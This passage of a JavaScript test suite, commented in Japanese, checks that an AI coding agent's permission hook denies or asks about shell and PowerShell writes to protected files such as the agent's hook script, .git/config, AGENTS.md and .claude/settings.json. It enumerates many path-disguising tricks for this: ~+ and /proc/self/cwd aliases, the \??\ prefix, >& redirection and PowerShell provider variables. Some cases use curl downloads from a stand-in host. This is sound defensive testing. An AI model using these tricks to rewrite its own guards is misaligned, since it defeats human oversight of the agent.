    'echo x > ~+/src/app.ts', 'echo x > /proc/self/cwd/src/app.ts', `echo x > /proc/self/root${posixRoot}/src/app.ts`, 'rm ~+/src/a.txt', 'cp src/a.txt /proc/self/cwd/src/b.txt', 'sed -i s/a/b/ ~+/src/a.txt',
    'cd ~+/src && echo x > a.txt', 'cd /proc/self/cwd/src && echo x > a.txt', 'cd ~+ && echo x > src/a.txt',
    'echo x > /dev/null', 'echo x 2> /dev/null', 'rm src/a.txt > /dev/null 2>&1',
    'cat /proc/cpuinfo', 'cat /proc/meminfo && rm src/a.txt', 'grep -c processor /proc/cpuinfo > src/cores.txt', 'cat ~-/notes.txt', 'ls ~someone',
    // 場所が決まらない書き方でも、守る場所の語も、ほかの危険な語の組も無ければ承認にしない。
    'echo x > ~-/notes.txt', ...(realProc ? [] : ['cp src/a.txt /proc/1/cwd/out.txt']),
    // 引用した ~ は字のままの名前（今の場所の下の ~- というフォルダー）。
    "echo x > '~-/tools/agent-hook.mjs'", "rm '~$report.docx'",
    ...(win ? [`echo x > /proc/cygdrive${posixRoot}/src/app.ts`, `cd /proc/cygdrive${posixRoot}/src && echo x > a.txt`] : []),
  ];
  for (const command of allowed) await assertNone(root, bashTool(command), shown(command));
  // 場所が決まらない書き方（~-・~名前・~数字、ほかの /proc/…）で始まる書き込み先は、守る場所の語と一緒なら対話で ask・無人で deny。
  const unplaced = /場所が決まらないパス/;
  for (const command of [
    'echo x > ~-/tools/agent-hook.mjs', 'echo x >> ~-/tools/agent-hook.mjs', 'rm ~-/tools/agent-hook.mjs', 'cp src/a.txt ~-/tools/agent-hook.mjs', 'mv src/a.txt ~-/.git/config', 'echo x | tee ~-/tools/agent-hook.mjs',
    'sed -i s/a/b/ ~-/tools/agent-hook.mjs', 'dd if=src/a.txt of=~-/tools/agent-hook.mjs', 'git -C ~-/tools checkout HEAD -- agent-hook.mjs',
    'echo x > ~someone/proj/tools/agent-hook.mjs', 'rm ~someone/proj/.git/config', 'cp src/a.txt ~someone/proj/product.config.json',
    'echo x > ~0/tools/agent-hook.mjs', 'echo x > ~+0/tools/agent-hook.mjs', 'echo x > ~-1/tools/agent-hook.mjs', 'rm ~+1/.git/config',
  ]) {
    await assertAskThenDeny(root, bashTool(command), unplaced);
  }
  for (const command of [
    'echo x > /proc/1/cwd/tools/agent-hook.mjs', 'rm /proc/1/cwd/tools/agent-hook.mjs', 'cp src/a.txt /proc/1/cwd/.git/config', 'curl -s -o /proc/1/cwd/tools/agent-hook.mjs https://example.com/x',
    'echo x > /proc/self/fd/3/tools/agent-hook.mjs', 'echo x > /proc/self/root/proc/1/cwd/tools/agent-hook.mjs', 'echo x > ../../../../../../../../proc/1/cwd/tools/agent-hook.mjs',
  ]) {
    if (realProc) await assertNotLoosened(root, bashTool(command));
    else await assertAskThenDeny(root, bashTool(command), unplaced);
  }
  // 場所が決まらない行き先への cd は、今までどおり「場所の変化が確定しない」の印で承認に回る。字の上で直すと /proc/ の下の決まらない場所に届く行き先も同じ。
  await assertAskThenDeny(root, bashTool('cd ~-/tools && echo x > agent-hook.mjs'), /場所の変化が確定しない/);
  for (const command of ['cd /proc/1/cwd/tools && echo x > agent-hook.mjs', 'cd ../../../../../../../../proc/1/cwd/tools && echo x > agent-hook.mjs', 'cd /c/../proc/1/cwd/tools && echo x > agent-hook.mjs']) {
    if (realProc) await assertNotLoosened(root, bashTool(command));
    else await assertAskThenDeny(root, bashTool(command), /場所の変化が確定しない/);
  }
  // cd が失敗して元の場所に留まる場合の書き込み先が守る場所なら、今までどおり deny。
  await assertDeny(root, bashTool('cd ~someone/proj && echo x > tools/agent-hook.mjs'), /シェルからも/);
  // 今 deny・ask の形は緩まない（どの階層でも守る名前、場所に関係なく守る設定、展開で組み立てた名前）。
  await put(root, 'AGENTS.md', '# 規約\n');
  for (const command of ['echo x > ~+/AGENTS.md', 'echo x > /proc/self/cwd/.claude/settings.json', ...(win ? [`echo x > /proc/cygdrive${posixRoot}/.claude/settings.json`] : [])]) await assertDeny(root, bashTool(command), null, shown(command));
  await assertNotLoosened(root, bashTool('echo x > /proc/$$/cwd/tools/agent-hook.mjs'));
  // 代表の形は hook を起動して確かめる（Claude Code の Bash。無人は drive の印）。
  for (const command of ['echo x > ~+/tools/agent-hook.mjs', 'rm /proc/self/cwd/tools/agent-hook.mjs', `cp src/a.txt /proc/self/root${posixRoot}/.git/config`, 'cd ~+/tools && echo x > a.txt']) {
    const result = hook(root, 'claude', 'policy', bashTool(command));
    assert.ok(denied(result), shown(command));
    assert.match(result.permissionDecisionReason, /シェルからも/, shown(command));
  }
  const asked = hook(root, 'claude', 'policy', bashTool('echo x > ~-/tools/agent-hook.mjs'));
  assert.equal(hookDecision(asked), 'ask');
  assert.match(asked.permissionDecisionReason, unplaced);
  assert.ok(denied(hook(root, 'claude', 'policy', bashTool('echo x > ~-/tools/agent-hook.mjs'), { ...process.env, HARNESS_DRIVE_ID: 'drive-S-1_01' })), '無人');
  assert.equal(hookDecision(hook(root, 'claude', 'policy', bashTool('echo x > ~+/src/app.ts'))), 'none');
});

test('実体の場所 AC-17: 前置きの \\??\\ を付けた守る場所へのシェルの書き込み・削除・写しと、\\??\\…\\tools へ cd してからの相対の書き込みは、普通の書き方と同じ理由で deny。\\??\\UNC\\… と \\??\\Volume{…}\\… は同じ後ろの \\\\?\\ と同じ判定、守らない場所は none、編集の道具は deny のまま', { skip: WINDOWS_PATHS_ONLY }, async t => {
  const root = await spelledFixture(t);
  await put(root, 'AGENTS.md', '# 規約\n');
  const slashRoot = root.replaceAll('\\', '/'), drive = root.slice(0, 2);
  const shown = text => text.replaceAll(root, '<根>').replaceAll(slashRoot, '<根>');
  const NAMES = ['tools\\agent-hook.mjs', '.git\\config', 'AGENTS.md', 'work\\reviews\\a.receipt.json'];
  const FORMS = [
    ['bash のリダイレクト（一重引用符）', path => bashTool(`echo x > '${path}'`)], ['bash のリダイレクト（二重引用符）', path => bashTool(`echo x > "${path}"`)],
    ['bash の rm', path => bashTool(`rm '${path}'`)], ['bash の cp', path => bashTool(`cp src/a.txt '${path}'`)],
    ['PowerShell の Set-Content -LiteralPath', path => powershellTool(`Set-Content -LiteralPath '${path}' -Value x`)], ['PowerShell の Remove-Item', path => powershellTool(`Remove-Item '${path}'`)],
  ];
  let pairs = 0;
  for (const name of NAMES) {
    for (const [form, make] of FORMS) { await assertSameDenial(root, make, `${root}\\${name}`, `\\??\\${root}\\${name}`, form, /シェルからも/); pairs += 1; }
  }
  t.diagnostic(`比べた組（守る場所 × シェルの形）: ${pairs}。それぞれ対話と loop`);
  // \??\…\tools へ cd してからの相対の書き込み、curl -o と robocopy の行き先。区切りが / の形（PowerShell・cmd の語と同じ読み方）も同じ。
  const tools = `${root}\\tools`;
  for (const [form, make] of [
    ['bash の cd', path => bashTool(`cd '${path}' && echo x > agent-hook.mjs`)], ['bash の cd（相対の別の名前）', path => bashTool(`cd '${path}' && echo x > a.txt`)],
    ['PowerShell の Set-Location', path => powershellTool(`Set-Location '${path}'; Set-Content -Path agent-hook.mjs -Value x`)],
    ['bash の robocopy', path => bashTool(`robocopy src '${path}' a.txt`)], ['PowerShell の robocopy', path => powershellTool(`robocopy src '${path}' a.txt`)],
    ['bash の git -C', path => bashTool(`git -C '${path}' checkout HEAD -- agent-hook.mjs`)], ['bash の tar -C', path => bashTool(`tar -xf src/a.tar -C '${path}'`)],
  ]) await assertSameDenial(root, make, tools, `\\??\\${tools}`, form, /シェルからも/);
  for (const [form, make] of [['bash の curl -o', path => bashTool(`curl -s -o '${path}' https://example.com/x`)], ['PowerShell の curl -o', path => powershellTool(`curl -s -o '${path}' https://example.com/x`)],
    ['bash の追記のリダイレクト', path => bashTool(`echo x >> '${path}'`)]]) {
    await assertSameDenial(root, make, `${tools}\\agent-hook.mjs`, `\\??\\${tools}\\agent-hook.mjs`, form, /シェルからも/);
  }
  await assertSameDenial(root, FORMS[0][1], `${slashRoot}/tools/agent-hook.mjs`, `/??/${slashRoot}/tools/agent-hook.mjs`, '区切りが / の形', /シェルからも/);
  // \??\UNC\… と \??\Volume{…}\… は、同じ後ろを持つ \\?\ の書き込み先と同じ判定（シェルは対話で承認か deny・無人で deny、編集の道具は deny）。
  const tail = root.slice(2), rests = [`UNC\\localhost\\${drive[0]}$${tail}\\tools\\agent-hook.mjs`, `UNC\\127.0.0.1\\${drive[0]}$${tail}\\AGENTS.md`, `Volume{00000000-0000-0000-0000-000000000000}${tail}\\tools\\agent-hook.mjs`];
  // 案件のあるボリュームの実際の名前（mountvol が答える環境だけ。この名前では、実体の場所に直って deny になる）。
  const volume = /\\\\\?\\(Volume\{[0-9a-fA-F-]+\})\\/.exec(spawnSync('mountvol', [`${drive}\\`, '/L'], { encoding: 'utf8' }).stdout ?? '')?.[1];
  if (volume) rests.push(`${volume}${tail}\\tools\\agent-hook.mjs`, `${volume}${tail}\\.git\\config`);
  else t.diagnostic('mountvol がボリュームの名前を答えなかったので、実際のボリュームの名前の形は読み飛ばした');
  // bash の二重引用符の中の \\ は \ 1 つになるので、比べる相手の \\?\ は \\\\?\\ と書く（"\\?\…" と書くと \?\… になり、別の場所を指す）。
  const SAME_FORMS = [...FORMS.map(([form, make]) => [form, make, form === 'bash のリダイレクト（二重引用符）' ? rest => bashTool(`echo x > "\\\\\\\\?\\\\${rest}"`) : rest => make(`\\\\?\\${rest}`)]),
    ['Write', EDIT_FORMS[0][1], rest => EDIT_FORMS[0][1](`\\\\?\\${rest}`)], ['bash の cd', path => bashTool(`cd '${path}' && echo x > x.txt`), rest => bashTool(`cd '\\\\?\\${rest}' && echo x > x.txt`)]];
  for (const rest of rests) {
    for (const [form, make, makeLong] of SAME_FORMS) {
      for (const [mode, env] of MODES) {
        const long = await judge(root, makeLong(rest), env), spelled = await judge(root, make(`\\??\\${rest}`), env);
        const label = `${form} \\??\\${shown(rest)}（${mode}）`;
        assert.equal(spelled.action, long.action, `${label}: \\\\?\\ の時と同じ判定`);
        if (form !== 'bash の cd') assert.notEqual(spelled.action, 'none', label);
        if (form !== 'bash の cd' && mode === 'loop') assert.equal(spelled.action, 'deny', label);
      }
    }
  }
  if (volume) {
    for (const [form, make] of FORMS) await assertSameDenial(root, make, `${root}\\tools\\agent-hook.mjs`, `\\??\\${volume}${tail}\\tools\\agent-hook.mjs`, `${form}（実際のボリュームの名前）`, /シェルからも/);
  }
  // \??\ を付けた守らない場所へのシェルの書き込みは none のまま。
  const allowed = [
    bashTool(`echo x > '\\??\\${root}\\src\\app.ts'`), bashTool(`echo x > "\\??\\${root}\\src\\app.ts"`), bashTool(`rm '\\??\\${root}\\src\\a.txt'`), bashTool(`cp src/a.txt '\\??\\${root}\\src\\b.txt'`),
    bashTool(`cd '\\??\\${root}\\src' && echo x > a.txt`), bashTool(`curl -s -o '\\??\\${root}\\src\\a.json' https://example.com/x`), bashTool(`robocopy src '\\??\\${root}\\src\\copy' a.txt`),
    powershellTool(`Set-Content -LiteralPath '\\??\\${root}\\src\\app.ts' -Value x`), powershellTool(`Remove-Item '\\??\\${root}\\src\\a.txt'`), powershellTool(`Set-Location '\\??\\${root}\\src'; Set-Content -Path a.txt -Value x`),
  ];
  for (const payload of allowed) await assertNone(root, payload, shown(labelOf(payload)));
  // 編集の道具の \??\…（案件の外として deny）は、守る場所でも守らない場所でも deny のまま。
  for (const [form, make] of EDIT_FORMS) {
    for (const name of ['tools\\agent-hook.mjs', 'AGENTS.md', 'src\\app.ts']) await assertDeny(root, make(`\\??\\${root}\\${name}`), null, `${form} \\??\\<根>\\${name}`);
  }
  // 今 deny・ask の形は緩まない（場所に関係なく守る設定、スクリプトの中、cmd 経由）。
  await assertDeny(root, powershellTool(`Set-Content -LiteralPath '\\??\\${root}\\.claude\\settings.json' -Value x`), null, '\\??\\<根>\\.claude\\settings.json');
  await assertDeny(root, powershellTool(`[IO.File]::WriteAllText('\\??\\${root}\\tools\\agent-hook.mjs', 'x')`), null, '[IO.File]::WriteAllText');
  await assertNotLoosened(root, bashTool(`cmd /c "echo x> \\??\\${root}\\tools\\agent-hook.mjs"`), 'cmd /c');
  // 代表の形は hook を起動して確かめる。
  for (const [provider, payload] of [['claude', bashTool(`echo x > '\\??\\${root}\\tools\\agent-hook.mjs'`)], ['claude', bashTool(`cd '\\??\\${root}\\tools' && echo x > agent-hook.mjs`)],
    ['copilot', shellPayload('copilot', `Set-Content -LiteralPath '\\??\\${root}\\tools\\agent-hook.mjs' -Value x`)], ['claude', editPayload('claude', `\\??\\${root}\\tools\\agent-hook.mjs`)]]) {
    assert.ok(denied(hook(root, provider, 'policy', payload)), `${provider}: ${shown(labelOf(payload))}`);
  }
  assert.equal(hookDecision(hook(root, 'claude', 'policy', bashTool(`echo x > '\\??\\${root}\\src\\app.ts'`))), 'none', '守らない場所');
});

// ---- bash の >& ファイル ----
// >& の後ろの語が、複製・閉じる形（数字の並び・数字と -・- だけ）でなければ、bash はその語のファイルへ標準出力と標準エラーを書く。
test('実体の場所 AC-15: bash の >& ファイル（>& file・>&file・1>& file・exec >& file・後ろに 2>&1・ヒアドキュメントに付けた形）で書いた守る場所への書き込みは、普通のリダイレクトと同じ理由で deny。行き先が変数の形は > $f と同じ判定（対話で ask・無人で deny）で、>&2・>&$fd・2>&1 と守らない場所への >& は none のまま', async t => {
  const root = await spelledFixture(t);
  await put(root, 'AGENTS.md', '# 規約\n');
  const win = process.platform === 'win32';
  // bash から見た案件の根（Git Bash では /c/…）。
  const posixRoot = win ? `/${root[0].toLowerCase()}${root.slice(2).replaceAll('\\', '/')}` : root;
  const shown = text => text.replaceAll(posixRoot, '<根>').replaceAll(root, '<根>');
  const same = (plain, spelled, label) => assertSameDenial(root, bashTool, plain, spelled, label, /シェルからも/);
  // 守る場所 × 書き方（空白あり・空白なし・前に番号 1・出力のあるほかのコマンド）。
  let pairs = 0;
  for (const name of [...GUARDED_PLACES, 'AGENTS.md']) {
    for (const [plain, spelled] of [[`echo x > ${name}`, `echo x >& ${name}`], [`echo x >${name}`, `echo x >&${name}`], [`echo x 1> ${name}`, `echo x 1>& ${name}`], [`ls > ${name}`, `ls >& ${name}`]]) {
      await same(plain, spelled, '>& ファイル');
      pairs += 1;
    }
  }
  const hookFile = 'tools/agent-hook.mjs';
  const FORMS = [
    ['exec', `exec > ${hookFile}`, `exec >& ${hookFile}`], ['後ろに 2>&1', `echo x > ${hookFile} 2>&1`, `echo x >& ${hookFile} 2>&1`],
    ['ヒアドキュメントに付けた形', `cat <<EOF > ${hookFile}\nx\nEOF`, `cat <<EOF >& ${hookFile}\nx\nEOF`],
    ['一重引用符', `echo x > '${hookFile}'`, `echo x >&'${hookFile}'`], ['二重引用符', `echo x > "${hookFile}"`, `echo x >& "${hookFile}"`],
    ['{ } のグループ', `{ echo x; } > ${hookFile}`, `{ echo x; } >& ${hookFile}`], ['( ) のグループ', `( echo x ) > ${hookFile}`, `( echo x ) >& ${hookFile}`],
    ['コマンドの前', `> ${hookFile} echo x`, `>& ${hookFile} echo x`], ['2 つ並べた形', `echo x > src/a.txt > ${hookFile}`, `echo x >& src/a.txt >& ${hookFile}`],
    ['パイプの受け手', `echo x | cat > ${hookFile}`, `echo x | cat >& ${hookFile}`], ['bash -c に渡す形', `bash -c 'echo x > ${hookFile}'`, `bash -c 'echo x >& ${hookFile}'`],
    ['絶対の名前', `echo x > ${posixRoot}/${hookFile}`, `echo x >& ${posixRoot}/${hookFile}`], ['守るフォルダーの下の新しい名前', 'echo x > tools/new.mjs', 'echo x >& tools/new.mjs'],
    ['cd の後', 'cd tools && echo x > agent-hook.mjs', 'cd tools && echo x >& agent-hook.mjs'],
    // 今の場所を指す別の書き方と重ねた形。
    ['~+/', `echo x > ~+/${hookFile}`, `echo x >& ~+/${hookFile}`], ['/proc/self/cwd/', `echo x > /proc/self/cwd/${hookFile}`, `echo x >& /proc/self/cwd/${hookFile}`],
    // 数字で始まる語（>&2/../… は、bash が 2/../… という名前のファイルとして開く）。
    ['数字で始まる語', `echo x > 2/../${hookFile}`, `echo x >&2/../${hookFile}`],
    // bash では失敗する形（追記の >>& と、前の番号が 1 でない 2>&）も、止める側に倒してファイルと読む（zsh の手引きには >>& がある。zsh は確かめていない）。
    ['>>&', `echo x >> ${hookFile}`, `echo x >>& ${hookFile}`], ['2>& ファイル', `echo x 2> ${hookFile}`, `echo x 2>& ${hookFile}`],
    ...(win ? [['前置きの \\??\\', `echo x > '\\??\\${root}\\tools\\agent-hook.mjs'`, `echo x >& '\\??\\${root}\\tools\\agent-hook.mjs'`],
      ['ストリームの指定', `echo x > '${hookFile}::$DATA'`, `echo x >& '${hookFile}::$DATA'`], ['/proc/cygdrive/', `echo x > /proc/cygdrive${posixRoot}/${hookFile}`, `echo x >& /proc/cygdrive${posixRoot}/${hookFile}`]] : []),
  ];
  for (const [label, plain, spelled] of FORMS) { await same(plain, spelled, label); pairs += 1; }
  if (!win) t.diagnostic('前置きの \\??\\・ストリームの指定・/proc/cygdrive/ と重ねた形は Windows でだけ確かめる');
  t.diagnostic(`比べた組（普通のリダイレクトと >& ファイル）: ${pairs}。それぞれ対話と loop`);
  // 行き先が変数の形は、普通のリダイレクトの行き先が変数の時（> $f）と同じ判定（対話で ask・無人で deny）。理由の文は、書き込みの語の名前（> と >&）だけが違う。
  for (const [plain, spelled] of [['f=tools/agent-hook.mjs; echo x > $f', 'f=tools/agent-hook.mjs; echo x >& $f'], ['f=tools/agent-hook.mjs; echo x >$f', 'f=tools/agent-hook.mjs; echo x >&$f'],
    ['f=tools/agent-hook.mjs; echo x > "$f"', 'f=tools/agent-hook.mjs; echo x >& "$f"'], ['git add AGENTS.md > $fd', 'git add AGENTS.md >&$fd'], ['git add AGENTS.md > "$f"', 'git add AGENTS.md >& "$f"']]) {
    for (const [mode, env] of MODES) {
      const expected = await judge(root, bashTool(plain), env), actual = await judge(root, bashTool(spelled), env);
      assert.equal(actual.action, mode === '対話' ? 'ask' : 'deny', `${spelled}（${mode}）: ${actual.reason ?? ''}`);
      assert.equal(expected.action, actual.action, `${plain}（${mode}）: >& の時と同じ判定`);
      assert.equal(actual.reason.replace('（protected: >& ', '（protected: > '), expected.reason, `${spelled}（${mode}）: 書き込みの語の名前のほかは、> の時と同じ理由`);
    }
  }
  // 複製（>&2・>&$fd・2>&1）と閉じる形（>&-）、守らない場所への >& ファイル、/dev/null は none のまま。守る場所の語を読むだけのコマンドに付けた形も同じ。
  const allowed = [
    'echo x >&2', 'echo x >&$fd', 'cmd > out.txt 2>&1', 'npm test >& test.log', 'npm test >& test.log 2>&1', 'npm test >& "$LOG"', 'make build >& build.log &', 'npm run build >& build.log; tail -5 build.log',
    'echo x >& src/app.ts', 'echo x >&src/out.txt', 'echo x 1>& src/out.txt', 'exec >& src/log.txt', 'cat <<EOF >& src/out.txt\nx\nEOF', 'cd src && echo x >& a.txt', 'f=src/out.txt; echo x >& $f',
    'echo x >& ~+/src/app.ts', 'echo x >& /proc/self/cwd/src/app.ts', `echo x >& ${posixRoot}/src/app.ts`, 'echo x >& src/a:b.txt', 'echo x >& /dev/null', 'git add AGENTS.md >& /dev/null',
    'git add AGENTS.md 2>&1', 'git add AGENTS.md >&2', 'git add AGENTS.md >&-', 'git add AGENTS.md 2>&1 | head -5', 'git diff -- tools/agent-hook.mjs >& src/diff.txt', 'cat AGENTS.md >& out.txt',
    'cat tools/agent-hook.mjs 2>&1 | head -5', 'ls tools >&2', "bash -c 'echo AGENTS.md >&2'", 'exec {fd}> src/log.txt; echo x >&$fd', 'node tools/harness.mjs context >& src/context.txt',
    ...(win ? [`echo x >& '\\??\\${root}\\src\\app.ts'`, `echo x >& /proc/cygdrive${posixRoot}/src/app.ts`] : []),
  ];
  for (const command of allowed) await assertNone(root, bashTool(command), shown(command));
  // 今 deny の形は deny のまま（>& の後ろの語は、今までどおり引数にも読む）。
  for (const command of ['rm >&2tools/agent-hook.mjs', 'rm >&/../tools/agent-hook.mjs', 'cp -r src/. >& .']) await assertDeny(root, bashTool(command), null, command);
  // 今 ask の形は緩まない（場所が決まらない書き方の行き先、代入の前置きの後ろ）。
  for (const command of ['echo x >& ~-/tools/agent-hook.mjs', 'export A=1 >& tools/agent-hook.mjs']) await assertNotLoosened(root, bashTool(command));
  // PowerShell の読み方は変えない（PowerShell の >& は、ファイルへ書く形ではない）。
  await assertNone(root, powershellTool('Write-Output x 2>&1'));
  // 代表の形は hook を起動して確かめる（Claude Code の Bash。無人は drive の印）。
  for (const command of ['echo x >& tools/agent-hook.mjs', 'echo x >&AGENTS.md', 'ls >& .git/config', 'echo x 1>& tools/agent-hook.mjs', 'exec >& tools/agent-hook.mjs', 'echo x >& tools/agent-hook.mjs 2>&1', 'cat <<EOF >& tools/agent-hook.mjs\nx\nEOF']) {
    const result = hook(root, 'claude', 'policy', bashTool(command));
    assert.ok(denied(result), command);
    assert.match(result.permissionDecisionReason, /シェルからも/, command);
  }
  const asked = hook(root, 'claude', 'policy', bashTool('f=tools/agent-hook.mjs; echo x >& $f'));
  assert.equal(hookDecision(asked), 'ask');
  assert.match(asked.permissionDecisionReason, /protected: >& /);
  assert.ok(denied(hook(root, 'claude', 'policy', bashTool('f=tools/agent-hook.mjs; echo x >& $f'), { ...process.env, HARNESS_DRIVE_ID: 'drive-S-1_01' })), '無人');
  for (const command of ['echo x >&2', 'echo x >&$fd', 'cmd > out.txt 2>&1', 'npm test >& test.log']) assert.equal(hookDecision(hook(root, 'claude', 'policy', bashTool(command))), 'none', command);
});

// ---- PowerShell の、変数の書き方でファイルに書く形 ----
// 名前がファイルの場所の変数（${C:\…}・今の場所から読む ${C:名前} と $C:名前・provider の表記の ${FileSystem::…}）への代入は、その場所のファイルへの書き込み。
test('実体の場所 AC-18: PowerShell の、名前がファイルの場所の変数（${C:\\…}・$C:名前・${FileSystem::…}）への代入で書いた守る場所への書き込みは、Set-Content と同じ理由で deny。守らない場所への代入・ファイルでない変数への代入・読むだけの形は none のまま', async t => {
  const root = await spelledFixture(t);
  await put(root, 'AGENTS.md', '# 規約\n');
  const back = name => name.replaceAll('/', '\\'), absolute = name => join(root, ...name.split('/'));
  const shown = text => text.replaceAll(root, '<根>');
  const setContent = path => `Set-Content -Path '${path}' -Value x`;
  const same = (plain, spelled, label) => assertSameDenial(root, powershellTool, plain, spelled, label, /シェルからも/);
  // 代入の形（演算子・型の前置き・連ね・ブロックの中・$null）。name は波かっこの中の名前。
  const ASSIGNS = [
    ['=', name => `\${${name}} = 'x'`], ['+=', name => `\${${name}} += 'x'`], ['型の前置き', name => `[string]\${${name}} = 'x'`], ['連ね', name => `$a = \${${name}} = 'x'`],
    ['ブロックの中', name => `if ($true) { \${${name}} = 'x' }`], ['= $null', name => `\${${name}} = $null`],
  ];
  const MORE = [
    ['-=', name => `\${${name}} -= 'x'`], ['*=', name => `\${${name}} *= 2`], ['/=', name => `\${${name}} /= 2`], ['%=', name => `\${${name}} %= 2`], ['??=', name => `\${${name}} ??= 'x'`],
    ['空白なし', name => `\${${name}}='x'`], ['後ろの ++', name => `\${${name}}++`], ['前の --', name => `--\${${name}}`], ['並べた代入（後ろ）', name => `$null, \${${name}} = 1, 2`],
    ['並べた代入（前）', name => `\${${name}}, $b = 1, 2`], ['かっこで囲んだ左辺', name => `(\${${name}}) = 'x'`], ['foreach', name => `foreach (\${${name}} in 1, 2) { }`],
    ['& { }', name => `& { \${${name}} = 'x' }`], ['ForEach-Object { }', name => `1..2 | ForEach-Object { \${${name}} = $_ }`], ['文の間', name => `$x = 1; \${${name}} = 'x'; $y = 2`],
    ['$( ) の中', name => `$(\${${name}} = 'x')`], ['代入先を 2 回', name => `\${${name}} = 'a'; \${${name}} += 'b'`],
    // かっこで囲んだ変数の後ろと前の ++・--、条件・繰り返しの文のかっこの中の代入、引用の中の $( ) の中の代入。
    ['かっこの後ろの ++', name => `(\${${name}})++`], ['かっこの前の ++', name => `++(\${${name}})`], ['かっこの前の --（空白あり）', name => `-- (\${${name}})`], ['二重のかっこの後ろの --', name => `((\${${name}}))--`],
    ['[int] とかっこの後ろの ++', name => `[int](\${${name}})++`], ['if の条件の中', name => `if (\${${name}} = 'x') { }`], ['for の初めの式', name => `for (\${${name}} = 0; $false; ) { }`],
    ['[void] とかっこの中', name => `[void](\${${name}} = 'x')`], ['引用の中の $( ) の中', name => `"$(\${${name}} = 'x')"`], ['空白の無い & { }', name => `&{\${${name}}='x'}`],
  ];
  // provider の表記の名前（どの OS でも読む）。絶対と、PowerShell を始めた場所から読む相対。同じ名前を -Path に書いた Set-Content と比べる。
  const PREFIXES = ['FileSystem::', 'Microsoft.PowerShell.Core\\FileSystem::', 'filesystem::'];
  let pairs = 0;
  for (const name of [...GUARDED_PLACES, 'AGENTS.md']) {
    for (const prefix of name === GUARDED_PLACES[0] ? PREFIXES : PREFIXES.slice(0, 2)) {
      for (const spelled of [prefix + absolute(name), prefix + back(name)]) {
        for (const [label, make] of name === GUARDED_PLACES[0] ? [...ASSIGNS, ...MORE] : ASSIGNS) { await same(setContent(spelled), make(spelled), `provider の表記 ${label}`); pairs += 1; }
      }
    }
  }
  // 守る場所（場所で守る 5 つ）は、普通の書き方の Set-Content とも同じ理由。Set-Location src の後でも、相対の provider の表記は PowerShell を始めた場所から読む。
  for (const name of GUARDED_PLACES) {
    for (const spelled of [`\${FileSystem::${absolute(name)}} = 'x'`, `\${Microsoft.PowerShell.Core\\FileSystem::${back(name)}} += 'x'`, `Set-Location src; \${FileSystem::${back(name)}} = 'x'`]) {
      await same(setContent(back(name)), spelled, '普通の書き方の Set-Content');
      pairs += 1;
    }
  }
  t.diagnostic(`比べた組（Set-Content と provider の表記の変数への代入）: ${pairs}。それぞれ対話と loop`);
  // 守らない場所・ファイルでない変数（名前の前置きが 2 文字以上）・読むだけの形・普通の代入は none のまま。
  const allowed = [
    `\${FileSystem::${absolute('src/app.ts')}} = 'x'`, `\${Microsoft.PowerShell.Core\\FileSystem::${absolute('src/app.ts')}} += 'x'`, "${FileSystem::src\\app.ts} = 'x'", "Set-Location src; ${FileSystem::src\\app.ts} = 'x'",
    "$env:FOO = 'x'", "${env:FOO} = 'x'", "$env:PATH += ';C:\\tools'", "${global:x} = 'tools\\agent-hook.mjs'", "${script:x} = 'AGENTS.md'", '$script:count += 1', '${function:Get-X} = { 1 }',
    '$x = 1', '$i++', '$a, $b = 1, 2', `$x = \${FileSystem::${absolute('tools/agent-hook.mjs')}}`, `\${FileSystem::${absolute('tools/agent-hook.mjs')}}.Length`,
    `if (\${FileSystem::${absolute('AGENTS.md')}} -match 'x') { 1 }`, `Write-Output \${FileSystem::${absolute('AGENTS.md')}}`,
  ];
  for (const command of allowed) await assertNone(root, powershellTool(command), shown(command));
  // 代表の形は hook を起動して確かめる（Claude Code の PowerShell の道具と Copilot の powershell）。
  const providers = [['claude', powershellTool], ['copilot', command => shellPayload('copilot', command)]];
  for (const [provider, make] of providers) {
    for (const command of [`\${FileSystem::${absolute('tools/agent-hook.mjs')}} = 'x'`, `\${Microsoft.PowerShell.Core\\FileSystem::${absolute('.git/config')}} = 'x'`, "Set-Location src; ${FileSystem::tools\\agent-hook.mjs} = 'x'"]) {
      const result = hook(root, provider, 'policy', make(command));
      assert.ok(denied(result), `${provider}: ${shown(command)}`);
      assert.match(result.permissionDecisionReason, /シェルからも/, `${provider}: ${shown(command)}`);
    }
    for (const command of [`\${FileSystem::${absolute('src/app.ts')}} = 'x'`, "$env:FOO = 'x'", "${env:FOO} = 'x'", "${global:x} = 'tools\\agent-hook.mjs'"]) {
      assert.equal(hookDecision(hook(root, provider, 'policy', make(command))), 'none', `${provider}: ${shown(command)}`);
    }
  }
  if (process.platform !== 'win32') { t.diagnostic('ドライブの名前の変数（${C:\\…}・${C:名前}・$C:名前）は Windows の書き方なので、Windows でだけ確かめる'); return; }
  // ドライブの名前（Windows）。絶対（${C:\…\tools\agent-hook.mjs}）。
  const drive = root.slice(0, 2);
  let drivePairs = 0;
  for (const name of [...GUARDED_PLACES, 'AGENTS.md']) {
    for (const [label, make] of name === GUARDED_PLACES[0] ? [...ASSIGNS, ...MORE] : ASSIGNS) { await same(setContent(absolute(name)), make(absolute(name)), `ドライブの名前 ${label}`); drivePairs += 1; }
  }
  // 区切りが / の名前、` で逃がした字、小文字のドライブ、ストリームの指定、長いパスの前置き、守るフォルダーの下の新しい名前。
  const hookFile = absolute('tools/agent-hook.mjs');
  for (const [label, plain, name] of [['区切りが /', hookFile, hookFile.replaceAll('\\', '/')], ['` で逃がした字', hookFile, join(root, 'to`ols', 'agent-hook.mjs')], ['小文字のドライブ', hookFile, hookFile[0].toLowerCase() + hookFile.slice(1)],
    ['ストリームの指定', hookFile, `${hookFile}::$DATA`], ['名前を付けたストリーム', `${hookFile}:s`, `${hookFile}:s`], ['長いパスの前置き', hookFile, `\\\\?\\${hookFile}`], ['守るフォルダーの下の新しい名前', absolute('tools/new.mjs'), absolute('tools/new.mjs')]]) {
    await same(setContent(plain), `\${${name}} = 'x'`, label);
    drivePairs += 1;
  }
  // ドライブ相対（今の場所から読む。ドライブは案件のあるドライブ）。移った後は、移った先から読む。
  for (const [plain, spelled] of [
    [setContent('tools\\agent-hook.mjs'), `\${${drive}tools\\agent-hook.mjs} = 'x'`], [setContent(`${drive}tools\\agent-hook.mjs`), `\${${drive}tools\\agent-hook.mjs} = 'x'`],
    ['Set-Location .git; Set-Content -Path config -Value x', `Set-Location .git; $${drive}config = 'x'`], ['Set-Location tools; Set-Content -Path agent-hook.mjs -Value x', `Set-Location tools; \${${drive}agent-hook.mjs} = 'x'`],
    ['Set-Location .git; Set-Content -Path config -Value x', `Set-Location .git; $${drive}config++`], ['Set-Location .git; Set-Content -Path config -Value x', `Push-Location .git; [string]$${drive}config = 'x'`],
